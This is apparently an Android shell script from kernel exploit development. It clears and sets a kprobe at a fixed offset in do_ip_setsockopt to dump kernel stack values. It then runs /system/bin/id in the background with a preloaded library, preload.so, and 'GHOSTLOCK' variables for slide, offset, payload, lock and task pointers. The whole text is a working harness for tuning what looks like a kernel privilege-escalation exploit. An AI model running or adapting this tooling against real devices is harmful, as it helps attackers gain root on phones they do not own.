#!/system/bin/sh
ZL=$1; ZP=$2; ZC=$3; ZT=$4; OFF=$5
T=/sys/kernel/tracing
cd $T || exit 1
[ -e events/kprobes/enable ] && echo 0 > events/kprobes/enable 2>/dev/null
for d in events/kprobes/*; do [ -d "$d" ] && echo 0 > "$d/enable" 2>/dev/null; done
sleep 0.8
echo > kprobe_events || exit 1
# do_ip_setsockopt copy site: 0x474 (add x0,sp,#0x20; mov w2,#0x108; bl __arch_copy_from_user)
echo 'p:mem do_ip_setsockopt+0x474 a=+0xa0(%sp):u64 b=+0xa8(%sp):u64 c=+0xb0(%sp):u64 d=+0xb8(%sp):u64' > kprobe_events
cat kprobe_events
echo 1 > events/kprobes/mem/enable
echo 1 > tracing_on
echo > trace
cd /data/local/tmp
nohup env GHOSTLOCK_NOKALLSYMS=1 GHOSTLOCK_SLIDE_ONLY=1 GHOSTLOCK_NOFIRE=1 \
    GHOSTLOCK_SLIDE=1000 GHOSTLOCK_OFF=$OFF GHOSTLOCK_PAYLOAD=1 \
    GHOSTLOCK_LOCK=$ZL GHOSTLOCK_P=$ZP GHOSTLOCK_C=$ZC GHOSTLOCK_TASK=$ZT \
    LD_PRELOAD=/data/local/tmp/preload.so /system/bin/id \
    </dev/null >/dev/null 2>&1 &
sleep 1.5
echo 0 > tracing_on 2>/dev/null
sleep 0.2
grep 'mem:' $T/trace | tail -3
